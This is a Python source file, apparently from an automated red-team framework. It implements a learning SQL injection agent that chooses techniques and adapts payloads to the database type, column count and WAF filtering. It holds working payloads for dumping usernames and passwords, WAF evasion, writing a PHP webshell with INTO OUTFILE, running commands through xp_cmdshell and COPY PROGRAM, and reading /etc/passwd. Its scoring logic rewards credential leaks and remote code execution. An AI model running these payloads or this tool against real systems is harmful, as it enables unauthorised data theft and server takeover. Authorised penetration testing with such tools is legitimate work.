"""ARES - SQL Injection Specialist (SQLi)
=============================================
This specialist masters database attacks — injecting SQL code into
queries to extract data, bypass authentication, or achieve RCE.

HOW SQL INJECTION WORKS:
  A vulnerable app builds queries like: "SELECT * FROM users WHERE id=" + user_input
  If user_input is "1 UNION SELECT username,password FROM users--"
  The query becomes: SELECT * FROM users WHERE id=1 UNION SELECT username,password FROM users--
  The UNION adds a second query that dumps all usernames and passwords.

ATTACK TECHNIQUES (24 from taxonomy):
  Error-based:   UNION SELECT, extractvalue(), updatexml(), CONVERT()
  Blind boolean: AND 1=1 vs AND 1=2 (response difference = injection exists)
  Blind time:    SLEEP(5), pg_sleep(5), WAITFOR DELAY (response delay = injection)
  Stacked:       ; DROP TABLE, ; INSERT INTO (multiple statements)
  WAF bypass:    /*!50000UNION*/, uNiOn SeLeCt, /**/UNION/**/SELECT
  RCE escalation: INTO OUTFILE (webshell), xp_cmdshell, COPY PROGRAM
  NoSQL:         MongoDB $gt, $ne, $regex, $where operators

STATE SPACE (5 dimensions, ~240 states):
  1. dbms:          mysql/postgres/mssql/sqlite/unk (which database?)
  2. injection_type: unk/union/boolean_blind/time_blind (what works?)
  3. column_count:  unk/low/med/high (how many columns in the query?)
  4. filter_level:  none/basic/moderate/heavy (WAF strength)
  5. last_response: rce/data/err/nul (what happened last time?)

DBMS-SPECIFIC KNOWLEDGE:
  MySQL:      SLEEP(), extractvalue(), INTO OUTFILE, LOAD_FILE()
  PostgreSQL: pg_sleep(), COPY...PROGRAM, lo_export()
  MSSQL:      WAITFOR DELAY, xp_cmdshell, CONVERT()
  Oracle:     UTL_INADDR, DBMS_PIPE.RECEIVE_MESSAGE()
  SQLite:     randomblob(), ATTACH DATABASE
"""

from __future__ import annotations
import urllib.parse

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class SQLiSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'sqli'
    SPECIALIST_NAME = 'SQL Injection'
    ATTACK_CLASS = 'sql_injection'

    AVAILABLE_ACTIONS = [
        'union_select', 'union_string_extract', 'blind_boolean',
        'blind_time_mysql', 'blind_time_postgres', 'blind_time_mssql',
        'error_based_mysql', 'error_based_mssql', 'error_extractvalue',
        'error_updatexml',
        'stacked_query', 'comment_bypass', 'case_bypass', 'space_bypass',
        'hex_encode', 'probe_dbms', 'probe_columns',
        # RCE escalation
        'outfile_webshell', 'xp_cmdshell', 'copy_program', 'load_file',
        # NoSQL
        'nosql_mongo', 'nosql_operator',
        # ORM
        'orm_hql',
    ]

    SEED_PAYLOADS = get_all_payloads('sqli')[:30] or [
        "' OR '1'='1", "1 UNION SELECT NULL--", "' AND 1=1--",
        "' AND SLEEP(5)--", "1; SELECT 1--", "' ORDER BY 10--",
        "1 UNION SELECT NULL,NULL--", "' OR 1=1#",
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'union_select': "' UNION SELECT NULL--",
        'union_string_extract': "' UNION SELECT username,password FROM users--",
        'blind_boolean': "' AND 1=1--",
        'blind_time_mysql': "' AND SLEEP(5)--",
        'blind_time_postgres': "'; SELECT pg_sleep(5)--",
        'error_based_mysql': "' AND extractvalue(1,concat(0x7e,version()))--",
        'error_based_mssql': "' AND 1=convert(int,@@version)--",
        'stacked_query': "'; SELECT * FROM information_schema.tables--",
        'comment_bypass': "' /*!50000UNION*/ SELECT NULL--",
        'case_bypass': "' uNiOn SeLeCt NULL--",
        'space_bypass': "'/**/UNION/**/SELECT/**/NULL--",
        'hex_encode': "' UNION SELECT 0x61646d696e--",
        'probe_dbms': "' AND 1=1; SELECT version()--",
        'probe_columns': "' ORDER BY 10--",
        # Extended from taxonomy
        'error_extractvalue': "' AND extractvalue(1,concat(0x7e,version()))--",
        'error_updatexml': "' AND updatexml(1,concat(0x7e,version()),1)--",
        'blind_time_mssql': "'; WAITFOR DELAY '0:0:5'--",
        'outfile_webshell': "' UNION SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'--",
        'xp_cmdshell': "'; EXEC xp_cmdshell 'whoami'--",
        'copy_program': "'; COPY ares FROM PROGRAM 'id'--",
        'load_file': "' UNION SELECT LOAD_FILE('/etc/passwd')--",
        'nosql_mongo': '{"$gt": ""}',
        'nosql_operator': '{"username": {"$ne": null}, "password": {"$ne": null}}',
        'orm_hql': "admin' AND SUBSTRING(password,1,1)='a'--",
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        dbms = self.specialty_knowledge.get('dbms', 'unk')
        injection_type = self.specialty_knowledge.get('injection_type', 'unk')
        columns = self._classify_columns()
        filter_level = self._detect_filter_level()
        response_type = self._last_response_type()
        return f'db{dbms}_i{injection_type}_c{columns}_f{filter_level}_r{response_type}'

    def _classify_columns(self) -> str:
        cols = self.specialty_knowledge.get('column_count', 0)
        if cols == 0: return 'unk'
        if cols <= 3: return 'low'
        if cols <= 8: return 'med'
        return 'high'

    def _detect_filter_level(self) -> str:
        blocked = self.specialty_knowledge.get('blocked_keywords', [])
        n = len(blocked)
        if n == 0: return 'none'
        if n <= 2: return 'basic'
        if n <= 5: return 'moderate'
        return 'heavy'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.6: return 'data'
        if last.fitness_score >= 0.3: return 'err'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, "' OR 1=1--")

        # Adjust for known DBMS
        dbms = self.specialty_knowledge.get('dbms', '')
        if dbms == 'mysql' and 'pg_sleep' in base:
            base = base.replace('pg_sleep(5)', 'SLEEP(5)')
        elif dbms == 'postgres' and 'SLEEP' in base:
            base = base.replace('SLEEP(5)', 'pg_sleep(5)')

        # Adjust column count for UNION attacks
        cols = self.specialty_knowledge.get('column_count', 1)
        if 'UNION SELECT NULL' in base and cols > 1:
            nulls = ','.join(['NULL'] * cols)
            base = base.replace('UNION SELECT NULL', f'UNION SELECT {nulls}')

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'id'
        return Payload(
            type='sqli', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        duration = response.get('duration', 0)
        result = SpecialistResult()

        # Data extraction success
        if any(w in body.lower() for w in ['password', 'admin', 'root@', 'information_schema']):
            result.success = True
            result.fitness_score = 0.95
            result.reward = 10.0
            return result

        # RCE via SQLi (into outfile, xp_cmdshell)
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Time-based blind confirmed
        if duration > 4.5:
            result.fitness_score = 0.8
            result.reward = 6.0
            result.learned_facts['injection_type'] = 'time_blind'
            return result

        # Error-based info leak
        if any(w in body.lower() for w in ['syntax error', 'mysql', 'postgresql',
                                             'ora-', 'mssql', 'sqlite']):
            result.fitness_score = 0.6
            result.reward = 3.0
            # Learn DBMS type
            if 'mysql' in body.lower():
                result.learned_facts['dbms'] = 'mysql'
            elif 'postgresql' in body.lower() or 'postgres' in body.lower():
                result.learned_facts['dbms'] = 'postgres'
            elif 'mssql' in body.lower() or 'microsoft' in body.lower():
                result.learned_facts['dbms'] = 'mssql'
            elif 'sqlite' in body.lower():
                result.learned_facts['dbms'] = 'sqlite'
            return result

        # Boolean-based differential
        if status == 200 and body:
            last_body = self.specialty_knowledge.get('last_response_body', '')
            if last_body and len(body) != len(last_body) and abs(len(body) - len(last_body)) > 50:
                result.fitness_score = 0.5
                result.reward = 2.0
                result.learned_facts['injection_type'] = 'boolean_blind'

        # Server error
        if status == 500:
            result.fitness_score = 0.3
            result.reward = 0.5

        # Blocked
        if any(w in body.lower() for w in ['blocked', 'forbidden', 'waf']):
            result.fitness_score = 0.15
            result.reward = -0.5

        if result.fitness_score == 0:
            result.reward = -1.0

        # Remember response for differential analysis
        result.learned_facts['last_response_body'] = body[:200]
        return result
